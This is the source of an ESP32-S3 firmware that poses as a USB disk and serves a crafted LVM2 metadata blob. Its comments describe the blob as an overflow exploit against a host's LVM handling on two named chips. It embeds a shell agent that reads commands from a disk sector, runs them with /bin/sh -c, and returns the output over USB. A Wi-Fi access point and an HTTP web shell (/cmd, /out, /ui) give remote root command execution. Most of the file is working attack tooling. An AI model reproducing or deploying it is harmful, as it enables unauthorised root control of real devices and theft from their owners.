/*
 * ESP32-S3 USB Mass Storage gadget for the 300.12 LVM trigger chain + root command channel.
 *
 * Hybrid DAS: same blob the USB-stick flow uses (lvm_usb.py), served from RAM.
 * Two chips, pick one below: AMD (Ryzen, B_66030) or Atom (Intel MCU2, B_6a040).
 *
 * Virtual disk layout (128 MiB, all in RAM):
 *   LBA 0..20      PV blob (loader in sector 0 + LVM2 metadata, 10752 B)
 *   LBA 131072     agent shell script (served to the loader, 16 sectors)
 *   LBA 131200     command sector (written over HTTP /cmd)
 *   LBA 131264     command output (captured into RAM)
 *   LBA 131328     command status (captured into RAM)
 *   LBA 131329     hit marker byte ('L' = loader ran = exploit landed)
 *
 * HTTP (AP lvm-gadget / lvmtest123):
 *   /            telemetry JSON
 *   /events      SCSI event log
 *   /cmd?x=...   set a command (or POST raw body); returns id
 *   /out         status + output of current command
 *   /ui          minimal web shell
 *   /reset       clear telemetry counters
 *
 * blob headers are generated: cd mac && python3 lvm_usb.py --emit-esp32-headers ../esp32/lvm_gadget
 */

#include <Arduino.h>
#include <stdio.h>
#include <string.h>
#include <freertos/FreeRTOS.h>
#include <freertos/task.h>
#include "USB.h"
#include "USBMSC.h"
#include <WiFi.h>
#include <WebServer.h>
#include <esp_system.h>

// ── chip select: 0 = AMD (Ryzen, B_66030), 1 = Atom (Intel MCU2, B_6a040) ──
#define G_CHIP_ATOM 1

#include "usb_blob_amd.h"
#include "usb_blob_atom.h"

#if G_CHIP_ATOM
static const uint8_t *const G_BLOB = usb_blob_atom;
static const uint32_t G_BLOB_LEN = USB_BLOB_ATOM_LEN;
static const char *const G_CHIP = "atom";
#else
static const uint8_t *const G_BLOB = usb_blob_amd;
static const uint32_t G_BLOB_LEN = USB_BLOB_AMD_LEN;
static const char *const G_CHIP = "amd";
#endif

#if defined(ARDUINO_USB_MODE) && (ARDUINO_USB_MODE == 1)
#error "Tools -> USB Mode must be 'USB-OTG (TinyUSB)'; Hardware CDC/JTAG mode cannot run USBMSC."
#endif

static const uint32_t SECTOR_SIZE = 512;
static const uint32_t BLOCK_COUNT = 262144;   // 128 MiB

static const uint32_t AGENT_LBA = 131072;
static const uint32_t AGENT_MAX = 8192;
static const uint32_t CMD_LBA   = 131200;
static const uint32_t OUT_LBA   = 131264;
static const uint32_t OUT_MAX   = 16384;
static const uint32_t STAT_LBA  = 131328;
static const uint32_t RAN_LBA   = 131329;      // loader writes 'L' here once it runs

static const char *AP_SSID = "lvm-gadget";
static const char *AP_PASS = "lvmtest123";

USBMSC MSC;
WebServer server(80);

static const char AGENT_SCRIPT[] = R"AGENT(#!/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
export PATH
D="${D:-/dev/sda}"
[ -b "$D" ] || D=/dev/sda
printf X | dd of="$D" bs=512 seek=131400 conv=notrunc,sync,fsync 2>/dev/null
T=""
for d in /run/lvm /run /dev/shm /tmp /root /var/run; do
  [ -d "$d" ] || continue
  ( : > "$d/.lvmt" ) 2>/dev/null || continue
  rm -f "$d/.lvmt" 2>/dev/null
  T="$d"; break
done
[ -n "$T" ] && echo $$ > "$T/.lvmagent.pid" 2>/dev/null
printf A | dd of="$D" bs=512 seek=131408 conv=notrunc,sync,fsync 2>/dev/null
last=""
nl='
'
while true; do
  [ -x /sbin/blockdev ] && /sbin/blockdev --flushbufs "$D" 2>/dev/null
  sec=$(dd if="$D" bs=512 skip=131200 count=1 iflag=direct 2>/dev/null)
  printf 1 | dd of="$D" bs=512 seek=131416 conv=notrunc,sync,fsync 2>/dev/null
  id=${sec%%"$nl"*}
  if [ -n "$id" ] && [ "$id" != "$last" ]; then
    printf 2 | dd of="$D" bs=512 seek=131424 conv=notrunc,sync,fsync 2>/dev/null
    cmd=${sec#*"$nl"}
    if [ -n "$T" ]; then
      /bin/sh -c "$cmd" > "$T/.lvm.out" 2>&1
      rc=$?
      printf 3 | dd of="$D" bs=512 seek=131432 conv=notrunc,sync,fsync 2>/dev/null
      dd if="$T/.lvm.out" of="$D" bs=512 seek=131264 count=32 conv=notrunc,sync,fsync 2>/dev/null
    else
      out=$(/bin/sh -c "$cmd" 2>&1)
      rc=$?
      printf 3 | dd of="$D" bs=512 seek=131432 conv=notrunc,sync,fsync 2>/dev/null
      [ -z "$out" ] || printf '%s' "$out" | dd of="$D" bs=512 seek=131264 count=32 conv=notrunc,sync,fsync 2>/dev/null
    fi
    printf 4 | dd of="$D" bs=512 seek=131440 conv=notrunc,sync,fsync 2>/dev/null
    printf '%s %s\n' "$id" "$rc" | dd of="$D" bs=512 seek=131328 conv=notrunc,sync,fsync 2>/dev/null
    printf 5 | dd of="$D" bs=512 seek=131448 conv=notrunc,sync,fsync 2>/dev/null
    last="$id"
  fi
  sleep 1
done
)AGENT";

static portMUX_TYPE g_mux = portMUX_INITIALIZER_UNLOCKED;

struct Event {
  uint32_t ms;
  uint32_t lba;
  uint32_t len;
  uint16_t off;
  uint8_t  op;    // 'R' read, 'W' write, 'S' start/stop
  uint8_t  arg;
};
static const int EV_MAX = 160;
static Event g_ev[EV_MAX];
static int g_ev_head = 0;
static int g_ev_count = 0;

static uint32_t g_reads = 0;
static uint32_t g_writes = 0;
static uint32_t g_first_read_lba = 0xffffffffu;
static bool g_read_sector0 = false;
static bool g_read_label = false;
static bool g_read_mda = false;
static bool g_read_other = false;
static bool g_startstop = false;
static uint8_t g_ran_mark = 0;      // first byte of LBA 131329 written back by the loader ('L')
static bool g_ran = false;

static size_t g_agent_len = 0;
static uint8_t g_cmd_sector[SECTOR_SIZE];
static uint32_t g_cmd_id = 0;
static uint8_t g_out[OUT_MAX];
static volatile uint32_t g_out_len = 0;
static uint8_t g_stat[SECTOR_SIZE];
static volatile uint32_t g_stat_len = 0;
static uint8_t g_out_view[OUT_MAX + 1];
static char g_stat_view[SECTOR_SIZE + 1];

static void push_event_locked(uint8_t op, uint32_t lba, uint32_t len, uint16_t off, uint8_t arg) {
  Event &e = g_ev[g_ev_head];
  e.ms  = (uint32_t)millis();
  e.lba = lba;
  e.len = len;
  e.off = off;
  e.op  = op;
  e.arg = arg;
  g_ev_head = (g_ev_head + 1) % EV_MAX;
  if (g_ev_count < EV_MAX) {
    g_ev_count++;
  }
}

// ------------------------- USB MSC callbacks -------------------------

static int32_t msc_read(uint32_t lba, uint32_t offset, void *buffer, uint32_t bufsize) {
  uint8_t *out = (uint8_t *)buffer;
  uint64_t pos = (uint64_t)lba * SECTOR_SIZE + offset;
  uint64_t end = pos + bufsize;

  memset(out, 0, bufsize);

  if (pos < G_BLOB_LEN) {
    uint64_t n = G_BLOB_LEN - pos;
    if (n > bufsize) n = bufsize;
    memcpy(out, G_BLOB + (size_t)pos, (size_t)n);
  }

  uint64_t ao = (uint64_t)AGENT_LBA * SECTOR_SIZE;
  if (g_agent_len && pos < ao + g_agent_len && end > ao) {
    uint64_t a = (pos > ao) ? pos : ao;
    uint64_t b = (end < ao + g_agent_len) ? end : (ao + g_agent_len);
    memcpy(out + (size_t)(a - pos), AGENT_SCRIPT + (size_t)(a - ao), (size_t)(b - a));
  }

  uint64_t co = (uint64_t)CMD_LBA * SECTOR_SIZE;
  if (pos < co + sizeof(g_cmd_sector) && end > co) {
    uint64_t a = (pos > co) ? pos : co;
    uint64_t b = (end < co + sizeof(g_cmd_sector)) ? end : (co + sizeof(g_cmd_sector));
    portENTER_CRITICAL(&g_mux);
    memcpy(out + (size_t)(a - pos), g_cmd_sector + (size_t)(a - co), (size_t)(b - a));
    portEXIT_CRITICAL(&g_mux);
  }

  bool s0  = (pos < 1ULL * SECTOR_SIZE) && (end > 0);
  bool lab = (pos < 2ULL * SECTOR_SIZE) && (end > 1ULL * SECTOR_SIZE);
  bool mda = (pos < 21ULL * SECTOR_SIZE) && (end > 8ULL * SECTOR_SIZE);
  bool oth = (end > 21ULL * SECTOR_SIZE);

  portENTER_CRITICAL(&g_mux);
  g_reads++;
  if (g_first_read_lba == 0xffffffffu) {
    g_first_read_lba = lba;
  }
  g_read_sector0 |= s0;
  g_read_label   |= lab;
  g_read_mda     |= mda;
  g_read_other   |= oth;
  push_event_locked('R', lba, bufsize, (uint16_t)offset, 0);
  portEXIT_CRITICAL(&g_mux);

  return (int32_t)bufsize;
}

static int32_t msc_write(uint32_t lba, uint32_t offset, uint8_t *buffer, uint32_t bufsize) {
  uint64_t pos = (uint64_t)lba * SECTOR_SIZE + offset;
  uint64_t end = pos + bufsize;

  portENTER_CRITICAL(&g_mux);
  g_writes++;

  uint64_t oo = (uint64_t)OUT_LBA * SECTOR_SIZE;
  if (pos < oo + OUT_MAX && end > oo) {
    uint64_t a = (pos > oo) ? pos : oo;
    uint64_t b = (end < oo + OUT_MAX) ? end : (oo + OUT_MAX);
    memcpy(g_out + (size_t)(a - oo), buffer + (size_t)(a - pos), (size_t)(b - a));
    if ((uint32_t)(b - oo) > g_out_len) {
      g_out_len = (uint32_t)(b - oo);
    }
  }

  uint64_t so = (uint64_t)STAT_LBA * SECTOR_SIZE;
  if (pos < so + SECTOR_SIZE && end > so) {
    uint64_t a = (pos > so) ? pos : so;
    uint64_t b = (end < so + SECTOR_SIZE) ? end : (so + SECTOR_SIZE);
    memcpy(g_stat + (size_t)(a - so), buffer + (size_t)(a - pos), (size_t)(b - a));
    if ((uint32_t)(b - so) > g_stat_len) {
      g_stat_len = (uint32_t)(b - so);
    }
  }

  // LBA 131329 byte 0: loader's `printf L` — the first sign the overflow hit its target.
  uint64_t mo = (uint64_t)RAN_LBA * SECTOR_SIZE;
  if (pos <= mo && end > mo) {
    g_ran_mark = buffer[(size_t)(mo - pos)];
    g_ran = (g_ran_mark == (uint8_t)'L');
  }

  push_event_locked('W', lba, bufsize, (uint16_t)offset, 0);
  portEXIT_CRITICAL(&g_mux);

  return (int32_t)bufsize;
}

static bool msc_start_stop(uint8_t power_condition, bool start, bool load_eject) {
  portENTER_CRITICAL(&g_mux);
  g_startstop = true;
  push_event_locked('S', (uint32_t)power_condition, 0, 0,
                    (uint8_t)((start ? 1u : 0u) | (load_eject ? 2u : 0u)));
  portEXIT_CRITICAL(&g_mux);
  return true;
}

// ------------------------- HTTP handlers -------------------------

static void handleRoot() {
  char buf[512];
  uint32_t reads, writes, first_lba, cmd_id, out_len;
  bool s0, lab, mda, oth, ss, ran;
  uint8_t mark;

  portENTER_CRITICAL(&g_mux);
  reads = g_reads;
  writes = g_writes;
  first_lba = g_first_read_lba;
  cmd_id = g_cmd_id;
  out_len = g_out_len;
  s0 = g_read_sector0;
  lab = g_read_label;
  mda = g_read_mda;
  oth = g_read_other;
  ss = g_startstop;
  ran = g_ran;
  mark = g_ran_mark;
  portEXIT_CRITICAL(&g_mux);

  snprintf(buf, sizeof(buf),
           "{\"img\":\"%s\",\"chip\":\"%s\",\"reads\":%lu,\"writes\":%lu,\"read_sector0\":%s,"
           "\"read_label\":%s,\"read_mda\":%s,\"read_other\":%s,\"startstop\":%s,"
           "\"ran\":%s,\"ran_marker\":%u,"
           "\"first_read_lba\":%lu,\"cmd_id\":%lu,\"out_len\":%lu}",
           G_CHIP_ATOM ? "B_6a040" : "B_66030", G_CHIP,
           (unsigned long)reads, (unsigned long)writes,
           s0 ? "true" : "false", lab ? "true" : "false",
           mda ? "true" : "false", oth ? "true" : "false",
           ss ? "true" : "false",
           ran ? "true" : "false", (unsigned)mark,
           (unsigned long)first_lba, (unsigned long)cmd_id, (unsigned long)out_len);
  server.send(200, "application/json", buf);
}

static Event g_snap[EV_MAX];

static void handleEvents() {
  int n, head;
  portENTER_CRITICAL(&g_mux);
  memcpy(g_snap, g_ev, sizeof(g_snap));
  n = g_ev_count;
  head = g_ev_head;
  portEXIT_CRITICAL(&g_mux);

  String out;
  out.reserve((size_t)n * 40 + 16);
  int start = (head - n + EV_MAX) % EV_MAX;
  for (int i = 0; i < n; i++) {
    const Event &e = g_snap[(start + i) % EV_MAX];
    if (e.op == 'S') {
      out += "S ms=";
      out += String(e.ms);
      out += " power=";
      out += String(e.lba);
      out += " start=";
      out += String(e.arg & 1);
      out += " eject=";
      out += String((e.arg >> 1) & 1);
      out += "\n";
    } else {
      out += (char)e.op;
      out += " ms=";
      out += String(e.ms);
      out += " lba=";
      out += String(e.lba);
      out += " off=";
      out += String(e.off);
      out += " len=";
      out += String(e.len);
      out += "\n";
    }
  }
  server.send(200, "text/plain", out);
}

static void handleCmd() {
  String cmd = server.arg("x");
  if (cmd.length() == 0) {
    cmd = server.arg("plain");
  }
  if (cmd.length() == 0) {
    server.send(400, "text/plain", "usage: /cmd?x=CMD or POST body\n");
    return;
  }
  if (cmd.length() > 480) {
    cmd = cmd.substring(0, 480);
  }

  uint32_t id = esp_random();
  if (id == 0) id = 1;

  char idbuf[24];
  int n = snprintf(idbuf, sizeof(idbuf), "%lu\n", (unsigned long)id);

  portENTER_CRITICAL(&g_mux);
  g_cmd_id = id;
  memset(g_cmd_sector, ' ', sizeof(g_cmd_sector));
  int off = 0;
  for (int i = 0; i < n && off < (int)SECTOR_SIZE; i++) {
    g_cmd_sector[off++] = (uint8_t)idbuf[i];
  }
  for (size_t i = 0; i < cmd.length() && off < (int)SECTOR_SIZE; i++) {
    g_cmd_sector[off++] = (uint8_t)cmd[i];
  }
  memset(g_out, 0, sizeof(g_out));
  g_out_len = 0;
  memset(g_stat, 0, sizeof(g_stat));
  g_stat_len = 0;
  portEXIT_CRITICAL(&g_mux);

  char resp[64];
  snprintf(resp, sizeof(resp), "ok id=%lu len=%u\n",
           (unsigned long)id, (unsigned)cmd.length());
  server.send(200, "text/plain", resp);
}

static void handleOut() {
  uint32_t id, olen, slen;
  portENTER_CRITICAL(&g_mux);
  id = g_cmd_id;
  olen = g_out_len;
  if (olen > OUT_MAX) olen = OUT_MAX;
  memcpy(g_out_view, g_out, olen);
  slen = g_stat_len;
  if (slen > SECTOR_SIZE) slen = SECTOR_SIZE;
  memcpy(g_stat_view, g_stat, slen);
  portEXIT_CRITICAL(&g_mux);

  g_out_view[olen] = 0;
  g_stat_view[slen] = 0;

  while (olen > 0 && g_out_view[olen - 1] == 0) olen--;
  g_out_view[olen] = 0;
  while (slen > 0 && g_stat_view[slen - 1] == 0) slen--;
  g_stat_view[slen] = 0;

  unsigned long sid = 0;
  int rc = 0;
  bool done = false;
  if (slen > 0 && sscanf(g_stat_view, "%lu %d", &sid, &rc) == 2 && sid == id) {
    done = true;
  }

  char hdr[160];
  snprintf(hdr, sizeof(hdr), "STATUS=%s\nID=%lu\nRC=%d\nLEN=%u\n---\n",
           done ? "done" : "pending", (unsigned long)id, rc, (unsigned)olen);
  String resp(hdr);
  if (olen > 0) {
    resp += (const char *)g_out_view;
  }
  server.send(200, "text/plain", resp);
}

static const char UI_PAGE[] = R"HTML(<!doctype html>
<html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>lvm shell</title>
<style>
body{font-family:monospace;margin:16px;background:#111;color:#ddd}
input{width:72%;padding:8px;background:#222;color:#eee;border:1px solid #444}
button{padding:8px 14px}
pre{white-space:pre-wrap;background:#000;padding:10px;min-height:240px}
</style></head><body>
<h3>lvm agent (B_66030)</h3>
<input id=c placeholder="id; uname -a; ls -la /" autofocus>
<button onclick="run()">run</button>
<pre id=o>ready</pre>
<script>
let busy=false;
async function run(){
 const c=document.getElementById('c').value; if(!c||busy) return;
 busy=true; const o=document.getElementById('o'); o.textContent='pending...';
 try { await fetch('/cmd?x='+encodeURIComponent(c)); }
 catch(e){ o.textContent='cmd error '+e; busy=false; return; }
 let n=0;
 function poll(){
  fetch('/out').then(r=>r.text()).then(t=>{
   const m=t.match(/^STATUS=([^\n]+)/);
   if(m && m[1]==='done'){ o.textContent=t; busy=false; }
   else if(n++<300) setTimeout(poll,500);
   else { o.textContent='timeout\n'+t; busy=false; }
  }).catch(e=>{ if(n++<300) setTimeout(poll,500); else { o.textContent='out error '+e; busy=false; } });
 }
 setTimeout(poll,700);
}
document.getElementById('c').addEventListener('keydown',e=>{if(e.key==='Enter')run();});
</script></body></html>)HTML";

static void handleUi() {
  server.send(200, "text/html", UI_PAGE);
}

static void handleReset() {
  portENTER_CRITICAL(&g_mux);
  g_reads = 0;
  g_writes = 0;
  g_first_read_lba = 0xffffffffu;
  g_read_sector0 = false;
  g_read_label = false;
  g_read_mda = false;
  g_read_other = false;
  g_startstop = false;
  g_ran = false;
  g_ran_mark = 0;
  g_ev_head = 0;
  g_ev_count = 0;
  portEXIT_CRITICAL(&g_mux);
  server.send(200, "text/plain", "reset\n");
}

// ------------------------- setup / loop -------------------------

void setup() {
  g_agent_len = strlen(AGENT_SCRIPT);
  if (g_agent_len > AGENT_MAX) g_agent_len = AGENT_MAX;
  memset(g_cmd_sector, ' ', sizeof(g_cmd_sector));
  g_cmd_sector[0] = '\n';
  memset(g_out, 0, sizeof(g_out));
  memset(g_stat, 0, sizeof(g_stat));

  MSC.vendorID("ESP32");
  MSC.productID("LVM2-PV-Debug");
  MSC.productRevision("1.0");
  MSC.onRead(msc_read);
  MSC.onWrite(msc_write);
  MSC.onStartStop(msc_start_stop);
  MSC.mediaPresent(true);
  MSC.isWritable(true);
  MSC.begin(BLOCK_COUNT, SECTOR_SIZE);   // stores geometry; must precede USB.begin()
  USB.begin();

  WiFi.mode(WIFI_AP);
  WiFi.softAP(AP_SSID, AP_PASS);

  server.on("/", handleRoot);
  server.on("/events", handleEvents);
  server.on("/cmd", handleCmd);
  server.on("/out", handleOut);
  server.on("/ui", handleUi);
  server.on("/reset", handleReset);
  server.onNotFound([]() { server.send(404, "text/plain", "not found\n"); });
  server.begin();
}

void loop() {
  server.handleClient();
  delay(2);
}
